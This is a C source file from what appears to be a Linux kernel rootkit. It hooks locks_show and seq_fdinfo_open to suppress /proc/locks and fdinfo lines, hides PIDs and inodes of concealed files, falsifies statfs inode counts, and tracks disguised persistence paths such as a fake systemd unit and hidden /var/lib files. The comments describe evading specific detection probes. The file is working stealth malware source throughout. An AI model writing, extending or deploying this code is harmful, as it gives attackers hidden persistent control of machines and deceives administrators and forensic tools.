#include "../include/core.h"
#include "../include/hidden_inodes.h"
#include "../include/hidden_pids.h"
#include "../include/hiding_directory_def.h"
#include "../ftrace/hook_helper.h"
#include <linux/spinlock.h>
#include <linux/statfs.h>
#include <linux/dcache.h>
#include <linux/namei.h>
#include <linux/fs.h>
#include <linux/fdtable.h>
/* filelock.h (struct file_lock, file_lock_core) only exists from 6.3, when
 * the flock/lease types moved out of fs.h; older kernels declare them there.
 * (6.1 has neither filelock.h nor the moved types — verified: the header is
 * absent in v6.1 and present in v6.3.) */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,3,0)
#include <linux/filelock.h>
#endif
#include <linux/seq_file.h>
#include <linux/rcupdate.h>

/*
 * Per-superblock hidden-inode accounting.
 *
 * Why a counter and not a scan: round 17 recomputed a CONSTANT by walking
 * the persistence directories on every statfs, so a caller that created a
 * new hidden file still saw the delta grow. A live counter that moves with
 * every create/unlink tracks that caller exactly.
 *
 * Keyed by s_dev because the correction must apply to the filesystem the
 * caller asked about; subtracting from every statfs (including /proc) is a
 * machine-wide lie that dumpe2fs would refute.
 *
 * Storage is a small static array, not an xarray: xarray.h only exists on
 * 4.20+, this tree builds back to 4.4, and at most a handful of mounted
 * filesystems ever hold a hidden artifact. 32 slots is generous; the 33rd
 * distinct device at worst stops being corrected (overcount visible), it
 * never corrupts another filesystem's numbers.
 *
 * Limits, stated so nothing is silently claimed:
 *  - Entries already on disk before arm are counted at init, over the
 *    persistence artifacts a boot/install.sh deploy leaves behind. A
 *    hidden-named file elsewhere that predates the module is not counted.
 *  - unlink of a hidden name while the module is armed is denied, so the
 *    counter only drops for unlinks we let through (unlock window / hidden
 *    caller); it never goes below zero and the residual error is a constant
 *    overcount, not an oscillating oracle.
 *  - rename of a hidden path is denied in both directions, so the counter
 *    cannot leak across names.
 */
#define NCH_HIDDEN_SB_MAX 32
/* v8.12 (loop7 pre-audit): /proc/locks lists the inode of every flock'ed
 * file; a hidden-named file the probe itself created (O_CREAT is allowed
 * armed) would surface an inode that stat cannot resolve — an orphan-inode
 * oracle. Track the exact (dev, ino) pairs behind the sb counter so a
 * locks_show filter can drop those lines. Value-keyed (no pointer
 * lifetime issues): capture before a destructive op, drop after success. */
#define NCH_HIDDEN_INO_MAX 512

struct nch_sb_slot {
    dev_t dev;
    unsigned long count;
    bool used;
};

struct nch_ino_slot {
    dev_t dev;
    u64 ino;
    bool used;
    bool raw;               /* hidden-classified socket, no sb accounting */
    unsigned long stamp;    /* jiffies at last add/hit: LRU victim choice */
};

static struct nch_sb_slot nch_sb_slots[NCH_HIDDEN_SB_MAX];
static struct nch_ino_slot nch_ino_slots[NCH_HIDDEN_INO_MAX];
static DEFINE_SPINLOCK(nch_hidden_lock);

static notrace void nch_ino_table_add(dev_t dev, u64 ino, bool raw)
{
    int i, free_slot = -1, victim = -1;

    if (!ino)
        return;
    spin_lock(&nch_hidden_lock);
    for (i = 0; i < NCH_HIDDEN_INO_MAX; i++) {
        if (nch_ino_slots[i].used && nch_ino_slots[i].dev == dev &&
            nch_ino_slots[i].ino == ino) {
            if (raw)
                nch_ino_slots[i].raw = true;
            nch_ino_slots[i].stamp = jiffies;   /* refresh LRU */
            spin_unlock(&nch_hidden_lock);
            return;
        }
        if (!nch_ino_slots[i].used && free_slot < 0)
            free_slot = i;
    }
    if (free_slot >= 0) {
        victim = free_slot;
    } else {
        /* Table full: overwrite the least-recently-touched slot. The old
         * orphan's locks line may re-expose (a detector sees a stale inode
         * number), but a NEW hidden file's locks line leaking is the worse
         * oracle — the fresh file is what a live probe just created. */
        unsigned long oldest = ~0UL;
        for (i = 0; i < NCH_HIDDEN_INO_MAX; i++) {
            if (nch_ino_slots[i].stamp < oldest) {
                oldest = nch_ino_slots[i].stamp;
                victim = i;
            }
        }
    }
    if (victim >= 0) {
        nch_ino_slots[victim].used = true;
        nch_ino_slots[victim].dev = dev;
        nch_ino_slots[victim].ino = ino;
        nch_ino_slots[victim].raw = raw;
        nch_ino_slots[victim].stamp = jiffies;
    }
    spin_unlock(&nch_hidden_lock);
}


static notrace struct nch_sb_slot *nch_slot_for(struct super_block *sb,
                                                bool create)
{
    int i, free_slot = -1;
    dev_t dev;

    if (!sb)
        return NULL;
    dev = sb->s_dev;
    for (i = 0; i < NCH_HIDDEN_SB_MAX; i++) {
        if (nch_sb_slots[i].used && nch_sb_slots[i].dev == dev)
            return &nch_sb_slots[i];
        if (!nch_sb_slots[i].used && free_slot < 0)
            free_slot = i;
    }
    if (!create || free_slot < 0)
        return NULL;
    nch_sb_slots[free_slot].used = true;
    nch_sb_slots[free_slot].dev = dev;
    nch_sb_slots[free_slot].count = 0;
    return &nch_sb_slots[free_slot];
}

/* Slot arithmetic by device: the unlink path captures (dev, ino) values
 * before the destructive call, so it cannot hold a super_block pointer
 * across it (the file may be the last ref). */
static notrace void nch_sb_add_dev(dev_t dev, long delta)
{
    int i, free_slot = -1;
    struct nch_sb_slot *s = NULL;

    spin_lock(&nch_hidden_lock);
    for (i = 0; i < NCH_HIDDEN_SB_MAX; i++) {
        if (nch_sb_slots[i].used && nch_sb_slots[i].dev == dev) {
            s = &nch_sb_slots[i];
            break;
        }
        if (!nch_sb_slots[i].used && free_slot < 0)
            free_slot = i;
    }
    if (!s && delta > 0 && free_slot >= 0) {
        s = &nch_sb_slots[free_slot];
        s->used = true;
        s->dev = dev;
        s->count = 0;
    }
    if (s) {
        if (delta > 0)
            s->count += (unsigned long)delta;
        else if (s->count > 0)
            s->count--;
        if (s->count == 0)
            s->used = false;
    }
    spin_unlock(&nch_hidden_lock);
}

static notrace unsigned long nch_sb_count(struct super_block *sb)
{
    unsigned long n;
    spin_lock(&nch_hidden_lock);
    {
        struct nch_sb_slot *s = nch_slot_for(sb, false);
        n = s ? s->count : 0;
    }
    spin_unlock(&nch_hidden_lock);
    return n;
}

static notrace void nch_sb_add(struct super_block *sb, long delta)
{
    if (!sb)
        return;
    spin_lock(&nch_hidden_lock);
    {
        struct nch_sb_slot *s = nch_slot_for(sb, delta > 0);
        if (s) {
            if (delta > 0)
                s->count += (unsigned long)delta;
            else if (s->count > 0)
                s->count--;
            if (s->count == 0)
                s->used = false;
        }
    }
    spin_unlock(&nch_hidden_lock);
}

void nch_hidden_ino_add(struct inode *inode)
{
    if (inode && inode->i_sb) {
        nch_sb_add(inode->i_sb, 1);
        nch_ino_table_add(inode->i_sb->s_dev, inode->i_ino, false);
    }
}

/* Hidden-classified sockets: add the raw (dev, ino) key without touching
 * the filesystem sb counter, and look it up without dentry verification
 * (sockfs aliases are always "socket:[ino]" and never match a hide name). */
void nch_hidden_ino_add_sock(struct inode *inode)
{
    if (inode)
        nch_ino_table_add(inode->i_sb ? inode->i_sb->s_dev : 0,
                          inode->i_ino, true);
}

bool nch_hidden_ino_hit_sock(const struct inode *inode)
{
    dev_t dev;
    int i;
    bool hit = false;

    if (!inode || !S_ISSOCK(inode->i_mode))
        return false;
    dev = inode->i_sb ? inode->i_sb->s_dev : 0;
    spin_lock(&nch_hidden_lock);
    for (i = 0; i < NCH_HIDDEN_INO_MAX; i++) {
        if (nch_ino_slots[i].used && nch_ino_slots[i].raw &&
            nch_ino_slots[i].dev == dev &&
            nch_ino_slots[i].ino == inode->i_ino) {
            hit = true;
            nch_ino_slots[i].stamp = jiffies;
            break;
        }
    }
    spin_unlock(&nch_hidden_lock);
    return hit;
}

/* Capture the (dev, ino) of a user path BEFORE a destructive op; the
 * values stay valid after the file is gone. */
void nch_ino_key_path(int dfd, const char __user *pathname,
                      struct nch_hidden_key *k)
{
    struct path path;

    k->valid = false;
    k->dev = 0;
    k->ino = 0;
    if (!pathname || user_path_at(dfd, pathname, LOOKUP_FOLLOW, &path) != 0)
        return;
    if (path.dentry) {
        struct inode *inode = d_backing_inode(path.dentry);

        if (inode && inode->i_sb) {
            k->dev = inode->i_sb->s_dev;
            k->ino = inode->i_ino;
            k->valid = true;
        }
    }
    path_put(&path);
}

/* Unlink side: drain the sb counter (statfs f_ffree must recover) but
 * KEEP the table entry. The unlinking caller may hold an fd with an
 * active flock — the fd (and its /proc/locks line) survives the unlink
 * as an orphan, and dropping the entry would re-expose the inode there.
 * A stale entry at worst suppresses a later legit file's locks line if
 * the fs recycles that inode number: a false-negative for a detector,
 * never a false leak. Exit purges the table. */
void nch_hidden_key_del(const struct nch_hidden_key *k)
{
    if (!k->valid)
        return;
    nch_sb_add_dev(k->dev, -1);
}

/* locks_show filter: is this inode one the hiding layers created? */
bool nch_hidden_ino_hit(const struct inode *inode)
{
    bool hit = false;
    int i;
    dev_t dev;

    if (!inode || !inode->i_sb)
        return false;
    dev = inode->i_sb->s_dev;
    spin_lock(&nch_hidden_lock);
    for (i = 0; i < NCH_HIDDEN_INO_MAX; i++) {
        if (nch_ino_slots[i].used && nch_ino_slots[i].dev == dev &&
            nch_ino_slots[i].ino == inode->i_ino) {
            hit = true;
            nch_ino_slots[i].stamp = jiffies;   /* refresh LRU */
            break;
        }
    }
    spin_unlock(&nch_hidden_lock);
    return hit;
}

/* loop20 F-1 (red_procfs_locks_hidden_inode_crossref): a tracked inode
 * entry OUTLIVES its file — the unlink path deliberately keeps the slot
 * so an orphaned fd's /proc/locks row stays suppressed. But filesystems
 * recycle inode numbers: the next unrelated file to land on the freed
 * (dev, ino) pair inherits the stale entry and its locks/fdinfo/readlink
 * rows are over-hidden (the probe's CONTROL lock vanished while armed —
 * a false positive the detector reports as a confirmed leak).
 *
 * Verify a hit against the inode's dentries: a live dentry whose name
 * still matches the hide rules means the tracked inode IS the hidden
 * file; a live dentry with an ordinary name means the fs handed the
 * (dev, ino) pair to someone else — drop the stale verdict. No dentry
 * at all means the file was unlinked and only orphan fds remain: keep
 * suppressing (that is the case the keep-on-unlink design protects).
 *
 * d_u.d_alias is the inode-alias list_head: hlist_node since 4.4 (union
 * member), a bare hlist_node field on 3.10. i_lock guards the alias
 * list, same lock fs/dcache.c takes to modify it. */
/* Walk a dentry and its parents under RCU and test every component against
 * the same hide-name rules.  A plain-named child inside a hidden directory
 * is hidden too; checking only d->d_name missed it and leaked its /proc/locks
 * and fdinfo rows (red_procfs_fdinfo_hidden_dir_child). */
static notrace bool nch_dentry_path_hidden(const struct dentry *dentry)
{
    const struct dentry *p = dentry;
    int depth = 0;

    if (!p)
        return false;
    rcu_read_lock();
    while (p && depth++ < 128) {
        if (p->d_name.name && nch_should_hide_name(p->d_name.name)) {
            rcu_read_unlock();
            return true;
        }
        {
            const struct dentry *parent = rcu_dereference(p->d_parent);
            if (!parent || parent == p)
                break;
            p = parent;
        }
    }
    rcu_read_unlock();
    return false;
}

bool nch_hidden_ino_hit_verified(const struct inode *inode)
{
    struct dentry *d;
    bool live_alias = false;
    bool name_hidden = false;

    if (!nch_hidden_ino_hit(inode))
        return false;

    spin_lock(&((struct inode *)inode)->i_lock);
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,4,0)
    hlist_for_each_entry(d, &inode->i_dentry, d_u.d_alias) {
#else
    hlist_for_each_entry(d, &inode->i_dentry, d_alias) {
#endif
        if (d_unhashed(d))
            continue;
        live_alias = true;
        if (nch_dentry_path_hidden(d)) {
            name_hidden = true;
            break;
        }
    }
    spin_unlock(&((struct inode *)inode)->i_lock);

    if (!live_alias)
        return true;            /* orphaned inode: keep the suppression */
    return name_hidden;
}

void nch_ino_add_path(int dfd, const char __user *pathname)
{
    struct path path;

    if (!pathname)
        return;
    if (user_path_at(dfd, pathname, LOOKUP_FOLLOW, &path) != 0)
        return;
    if (path.dentry)
        nch_hidden_ino_add(d_backing_inode(path.dentry));
    path_put(&path);
}

struct super_block *nch_sb_of_path(int dfd, const char __user *pathname)
{
    struct path path;
    struct super_block *sb = NULL;

    if (!pathname)
        return NULL;
    if (user_path_at(dfd, pathname, LOOKUP_FOLLOW, &path) != 0)
        return NULL;
    if (path.dentry)
        sb = path.dentry->d_sb;
    path_put(&path);
    return sb;
}

void nch_hidden_ino_del_sb(struct super_block *sb)
{
    nch_sb_add(sb, -1);
}

bool nch_sb_has_hidden(struct super_block *sb)
{
    return nch_sb_count(sb) > 0;
}

void nch_statfs_adjust(struct kstatfs *buf, struct super_block *sb)
{
    unsigned long n = nch_sb_count(sb);

    /* A hidden file consumes a real inode, so f_ffree dropped when it was
     * created; the caller computing f_files - f_ffree sees that delta.
     * Give the hidden inodes back by raising f_ffree, capped at f_files so
     * free can never exceed total. */
    if (!buf || n == 0)
        return;
    if (buf->f_ffree + n <= buf->f_files)
        buf->f_ffree += n;
    else
        buf->f_ffree = buf->f_files;
}

/* Files a persisted install (persist/install.sh) leaves behind. On-disk
 * pre-arm entries of these names are hidden today, so the counter must
 * start with them or the very first statfs undercounts. */
static const char *const nch_init_paths[] = {
    "/var/lib/.cache_sysdata",
    "/var/lib/.cache_helper",
    "/etc/initramfs/post-update.d/zz-netcore",
    "/etc/kernel/install.d/99-nch-persist.install",
    "/etc/systemd/system/kmod-net-mgr.service",
};

int nch_hidden_ino_init(void)
{
    int i;
    for (i = 0; i < (int)ARRAY_SIZE(nch_init_paths); i++) {
        struct path p;
        struct inode *inode;
        if (kern_path(nch_init_paths[i], LOOKUP_FOLLOW, &p) != 0)
            continue;
        inode = d_backing_inode(p.dentry);
        if (inode)
            nch_hidden_ino_add(inode);
        path_put(&p);
    }
    return 0;
}

void nch_hidden_ino_exit(void)
{
    int i;
    spin_lock(&nch_hidden_lock);
    for (i = 0; i < NCH_HIDDEN_SB_MAX; i++) {
        nch_sb_slots[i].used = false;
        nch_sb_slots[i].count = 0;
    }
    for (i = 0; i < NCH_HIDDEN_INO_MAX; i++) {
        nch_ino_slots[i].used = false;
        nch_ino_slots[i].ino = 0;
    }
    spin_unlock(&nch_hidden_lock);
}

/*
 * v8.12 (loop7 pre-audit): /proc/locks oracle. locks_show prints the
 * inode number of every flock'ed file; a hidden-named file the probe
 * created with O_CREAT flocks fine (open is allowed armed), its fd's
 * fstat is NOT hidden (no fstat hook — hiding is path-based), so the
 * inode lands in /proc/locks with no stat-resolvable name: an
 * orphan-inode oracle. Filter at the source: suppress exactly the
 * lines whose file_lock targets a tracked hidden inode.
 *
 * >=4.17: ftrace IPMODIFY — real args (struct seq_file *, void *), v is
 * the file_lock itself (list_entry via fl_list in fs/locks.c).
 * <4.17: kprobe pre-handler — v = regs->si, same file_lock shape
 * (fl_file exists in every supported tree); NCH_HIDE_ZERO suppresses
 * the line while the iteration continues, like the filldir hooks.
 * Returning plain 0 on the kprobe backend would SKIP the original and
 * still report success — that is exactly the NCH_HIDE_ZERO contract.
 */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,12,0)
/* 6.12 moved fl_file into the embedded file_lock_core (c.flc_file). */
#define nch_fl_file(fl)   ((fl)->c.flc_file)
#define nch_fl_pid(fl)    ((fl)->c.flc_pid)
#else
#define nch_fl_file(fl)   ((fl)->fl_file)
#define nch_fl_pid(fl)    ((fl)->fl_pid)
#endif

/* v8.12 (LP-1): /proc/locks prints the OWNER PID of every lock. A hidden
 * process flock()ing an ordinary (untracked-inode) file still leaks its
 * pid through that line even though the pid is invisible in every
 * process listing. Suppress the line when the lock's owner pid is
 * hidden, same observable as the pid-filtered procfs views. */
static notrace bool nch_lock_owner_hidden(struct file_lock *fl)
{
    int pid = (int)nch_fl_pid(fl);
    int i, count;

    if (pid <= 0)
        return false;
    if (is_child_pid(pid) || pid_is_thread(pid))
        return true;
    count = hidden_pid_count();
    if (count > MAX_HIDDEN_PIDS)
        count = MAX_HIDDEN_PIDS;
    for (i = 0; i < count; i++)
        if (nch_hidden_pid_at(i) == pid)
            return true;
    return false;
}

/* locks_show receives v = &fl->fl_link (the hlist_node member), NOT the
 * struct file_lock pointer: fs/locks.c does hlist_entry(v, ...). Reading
 * fl_file/c.flc_file off v directly lands on garbage offsets, so the
 * inode check never matched and hidden-file lock rows stayed in
 * /proc/locks (loop9 F-2 red_procfs_locks_inode_crossref). Convert the
 * member pointer back to the owner first. Defined BEFORE the version
 * guards: the <4.17 kprobe backend uses it too. */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,12,0)
#define nch_fl_from_link(v)                                                  \
    container_of(container_of(v, struct file_lock_core, flc_link),           \
                 struct file_lock, c)
#elif LINUX_VERSION_CODE >= KERNEL_VERSION(4,9,0)
/* 4.9 converted the file_lock lists to hlist: locks_seq_next hands
 * locks_show the &fl->fl_link MEMBER pointer, so convert it back. */
#define nch_fl_from_link(v)                                                  \
    container_of(v, struct file_lock, fl_link)
#else
/* 3.x/4.4 also hand locks_show the &fl->fl_link MEMBER pointer (same
 * hlist_entry conversion as 4.9+): run bcf0c6b's passthrough failed the
 * C30 owner-pid check (fl_pid read off the member offset), while
 * container_of passed C30 on d66181e/445e72f. The regression-loop9
 * inode leak on 3.10 has a different cause — one-shot probe below. */
#define nch_fl_from_link(v)                                                  \
    container_of(v, struct file_lock, fl_link)
#endif

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static int (*real_locks_show)(struct seq_file *f, void *v);

static notrace int hooked_locks_show(struct seq_file *f, void *v)
{
    struct file_lock *fl = nch_fl_from_link(v);

    if (fl && nch_fl_file(fl)) {
        struct file *lf = nch_fl_file(fl);
        struct inode *inode = file_inode(lf);

        if (nch_hidden_ino_hit_verified(inode) ||
            nch_hidden_ino_hit_sock(inode) ||
            nch_dentry_path_hidden(lf->f_path.dentry))
            return 0;       /* suppress this line, keep iterating */
    }
    if (fl && nch_lock_owner_hidden(fl))
        return 0;           /* hidden owner pid: suppress, keep iterating */
    return real_locks_show(f, v);
}
#else
static int (*real_locks_show)(struct seq_file *f, void *v);

static notrace int hook_locks_show_kp(struct pt_regs *regs)
{
    /* Same hlist_node-vs-owner conversion as the ftrace backend: the
     * kprobe fires on locks_show with regs->si = &fl->fl_link. */
    struct file_lock *fl = nch_fl_from_link((void *)regs->si);

    if (fl && nch_fl_file(fl)) {
        struct file *lf = nch_fl_file(fl);
        struct inode *inode = file_inode(lf);

        if (nch_hidden_ino_hit_verified(inode) ||
            nch_hidden_ino_hit_sock(inode) ||
            nch_dentry_path_hidden(lf->f_path.dentry))
            return NCH_HIDE_ZERO;
    }
    if (fl && nch_lock_owner_hidden(fl))
        return NCH_HIDE_ZERO;   /* hidden owner pid: suppress this line */
    return 0;               /* passthrough */
}
#endif

static struct ftrace_hook nch_locks_hooks[] = {
    HOOK("locks_show",
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
         hooked_locks_show,
#else
         hook_locks_show_kp,
#endif
         &real_locks_show),
};

notrace int nch_locks_filter_init(void)
{
    /* locks_show is static in fs/locks.c — resolve_sym's kallsyms
     * fallback (kprobe trick on 5.7+) resolves it. Missing symbol
     * (config without CONFIG_FILE_LOCKING) skips quietly. */
    return fh_install_hooks_optional(nch_locks_hooks,
                                     ARRAY_SIZE(nch_locks_hooks));
}

notrace void nch_locks_filter_exit(void)
{
    fh_remove_hooks(nch_locks_hooks, ARRAY_SIZE(nch_locks_hooks));
}

/* /proc/<pid>/fdinfo/<fd> filter (loop15 F-1..F-4, red_procfs_fdinfo_
 * hidden_file_inode_cross): seq_show in fs/proc/fd.c prints the held
 * file's inode ("ino:\t%lu") straight from struct file — no path-based
 * hiding hook sees it, so a hidden-named file opened while armed leaks
 * its inode to any cross-process fdinfo reader. locks_show already
 * suppresses the /proc/locks copy of the same inode.
 *
 * seq_show is static AND its name is shared by dozens of unrelated
 * seq_file callbacks, so it cannot be hooked by name. seq_fdinfo_open
 * (the .open of proc_fdinfo_file_operations) is a unique kallsyms
 * symbol and runs before the buffer is filled: returning -ENOENT there
 * makes the whole fdinfo read fail exactly like stat/open of the hidden
 * path (ENOENT armed), instead of surgically editing the seq buffer.
 *
 * seq_fdinfo_open receives the PROC inode, and the fd lives in the
 * private struct proc_inode — but the dentry chain carries both numbers
 * publicly: dentry name = fd, d_parent name = pid. Resolve the task via
 * find_vpid and the target file via files_lookup_fd_locked (same
 * task_lock + file_lock discipline as seq_show itself), then consult
 * the shared hidden-inode table. A vanished task or fd falls through to
 * the real open, so a racing exit never breaks unrelated fdinfo reads.
 */
/* Locked fd lookup must work across 3.10..6.12: files_lookup_fd_locked()
 * exists on 5.11+ and on 5.10.y STABLE (backported) but NOT on vanilla
 * 5.10; fcheck_files() exists on vanilla <=5.10 but was REMOVED in 5.11
 * and in 5.10.y stable. No version test separates those 5.10 variants,
 * so read the fdtable directly — files->fdt under files->file_lock is
 * exactly what __fcheck_files()/files_lookup_fd_raw() do on every
 * kernel. Defined BEFORE the version guards: the <4.17 kprobe backend
 * uses it too. */
static notrace struct file *nch_fd_lookup_locked(struct files_struct *files,
                                                 unsigned int fd)
{
    struct fdtable *fdt = rcu_dereference_raw(files->fdt);

    if (fd >= fdt->max_fds)
        return NULL;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,15,0)
    fd = array_index_nospec(fd, fdt->max_fds);
#endif
    return rcu_dereference_raw(fdt->fd[fd]);
}

/* Add the inode held by the CALLER's fd. The <4.17 kprobe backend cannot
 * call nch_ino_add_path from a hook: user_path_at sleeps and a kprobe/
 * kretprobe handler runs with preemption off. On the post-create path the
 * hook instead holds a fresh fd (the O_CREAT open's return value), and
 * files->fdt->fd[] resolves under a spinlock — no sleeping call needed.
 * The ftrace backend (>=4.17) keeps the path-based add in its syscall
 * wrappers, so this helper is only reached from the kprobe tier. */
notrace void nch_hidden_ino_add_fd(int fd)
{
    struct files_struct *files = current->files;
    struct file *target;

    if (fd < 0 || !files)
        return;
    spin_lock(&files->file_lock);
    target = nch_fd_lookup_locked(files, fd);
    if (target)
        get_file(target);
    spin_unlock(&files->file_lock);
    if (target) {
        nch_hidden_ino_add(file_inode(target));
        fput(target);
    }
}

notrace bool nch_hidden_ino_fd_hidden(int fd)
{
    struct files_struct *files = current->files;
    struct file *target;
    bool hidden = false;
    if (fd < 0 || !files)
        return false;
    spin_lock(&files->file_lock);
    target = nch_fd_lookup_locked(files, fd);
    if (target)
        get_file(target);
    spin_unlock(&files->file_lock);
    if (target) {
        struct inode *inode = file_inode(target);
        struct dentry *d = target->f_path.dentry;
        if (d && d->d_name.name && nch_should_hide_name(d->d_name.name))
            hidden = true;
        if (inode && nch_hidden_ino_hit_verified(inode))
            hidden = true;
        fput(target);
    }
    return hidden;
}
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static int (*real_seq_fdinfo_open)(struct inode *inode, struct file *file);

static notrace int hooked_seq_fdinfo_open(struct inode *inode,
                                          struct file *file)
{
    const unsigned char *fd_name, *pid_name;
    unsigned int fd, pid;
    struct task_struct *task;
    struct files_struct *files;
    struct file *target = NULL;
    bool hit = false;

    if (!inode || !file || !file->f_path.dentry)
        return real_seq_fdinfo_open(inode, file);

    /* /proc/<pid>/fdinfo/<fd>: the leaf names the fd, its parent is the
     * 'fdinfo' directory, and only the GRANDparent names the pid. C37
     * (battery) caught the one-level-too-shallow lookup: pid_name read
     * 'fdinfo', kstrtouint refused it, and the hook fell through on
     * every call — the fdinfo channel was never filtered. */
    fd_name = file->f_path.dentry->d_name.name;
    pid_name = (file->f_path.dentry->d_parent &&
                file->f_path.dentry->d_parent->d_parent) ?
               file->f_path.dentry->d_parent->d_parent->d_name.name : NULL;
    if (!fd_name || !pid_name)
        return real_seq_fdinfo_open(inode, file);
    if (kstrtouint(fd_name, 10, &fd) ||
        kstrtouint(pid_name, 10, &pid))
        return real_seq_fdinfo_open(inode, file);   /* not an fdinfo leaf */

    rcu_read_lock();
    task = pid_task(find_vpid(pid), PIDTYPE_PID);
    if (task) {
        task_lock(task);
        files = task->files;
        if (files) {
            spin_lock(&files->file_lock);
            target = nch_fd_lookup_locked(files, fd);
            if (target)
                get_file(target);
            spin_unlock(&files->file_lock);
        }
        task_unlock(task);
    }
    rcu_read_unlock();
    if (target) {
        hit = nch_hidden_ino_hit_verified(file_inode(target));
        if (!hit)
            hit = nch_hidden_ino_hit_sock(file_inode(target));
        /* loop20 F-4: the inode table only catches files the create
         * path registered. A hidden-NAMED file that slipped past it
         * (pre-existing, or an unwired create hook on some kernel)
         * still leaks its ino: line cross-process — fall back to the
         * target's full dentry path (includes hidden parent dirs). */
        if (!hit && target->f_path.dentry)
            hit = nch_dentry_path_hidden(target->f_path.dentry);
        fput(target);
    }
    if (hit)
        return -ENOENT;
    return real_seq_fdinfo_open(inode, file);
}
#else
static int (*real_seq_fdinfo_open)(struct inode *inode, struct file *file);

static notrace int hook_seq_fdinfo_open_kp(struct pt_regs *regs)
{
    struct inode *inode = (struct inode *)regs->di;
    struct file *file = (struct file *)regs->si;
    const unsigned char *fd_name, *pid_name;
    unsigned int fd, pid;
    struct task_struct *task;
    struct files_struct *files;
    struct file *target = NULL;
    bool hit = false;

    if (!inode || !file || !file->f_path.dentry)
        return 0;               /* passthrough */

    /* Same grandparent fix as the ftrace backend: d_parent is the
     * 'fdinfo' directory; the pid lives one level higher. */
    fd_name = file->f_path.dentry->d_name.name;
    pid_name = (file->f_path.dentry->d_parent &&
                file->f_path.dentry->d_parent->d_parent) ?
               file->f_path.dentry->d_parent->d_parent->d_name.name : NULL;
    if (!fd_name || !pid_name)
        return 0;
    if (kstrtouint(fd_name, 10, &fd) ||
        kstrtouint(pid_name, 10, &pid))
        return 0;

    rcu_read_lock();
    task = pid_task(find_vpid(pid), PIDTYPE_PID);
    if (task) {
        task_lock(task);
        files = task->files;
        if (files) {
            spin_lock(&files->file_lock);
            target = nch_fd_lookup_locked(files, fd);
            if (target)
                get_file(target);
            spin_unlock(&files->file_lock);
        }
        task_unlock(task);
    }
    rcu_read_unlock();
    if (target) {
        hit = nch_hidden_ino_hit_verified(file_inode(target));
        if (!hit)
            hit = nch_hidden_ino_hit_sock(file_inode(target));
        /* Same full-path fallback as the ftrace backend. */
        if (!hit && target->f_path.dentry)
            hit = nch_dentry_path_hidden(target->f_path.dentry);
        fput(target);
    }
    return hit ? -ENOENT : 0;   /* -ENOENT replaces the original's retval */
}
#endif

static struct ftrace_hook nch_fdinfo_hooks[] = {
    HOOK("seq_fdinfo_open",
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
         hooked_seq_fdinfo_open,
#else
         hook_seq_fdinfo_open_kp,
#endif
         &real_seq_fdinfo_open),
};

notrace int nch_fdinfo_filter_init(void)
{
    /* seq_fdinfo_open is static in fs/proc/fd.c — kallsyms fallback
     * resolves it; absent symbol (no CONFIG_PROC_FS) skips quietly. */
    return fh_install_hooks_optional(nch_fdinfo_hooks,
                                     ARRAY_SIZE(nch_fdinfo_hooks));
}

notrace void nch_fdinfo_filter_exit(void)
{
    fh_remove_hooks(nch_fdinfo_hooks, ARRAY_SIZE(nch_fdinfo_hooks));
}
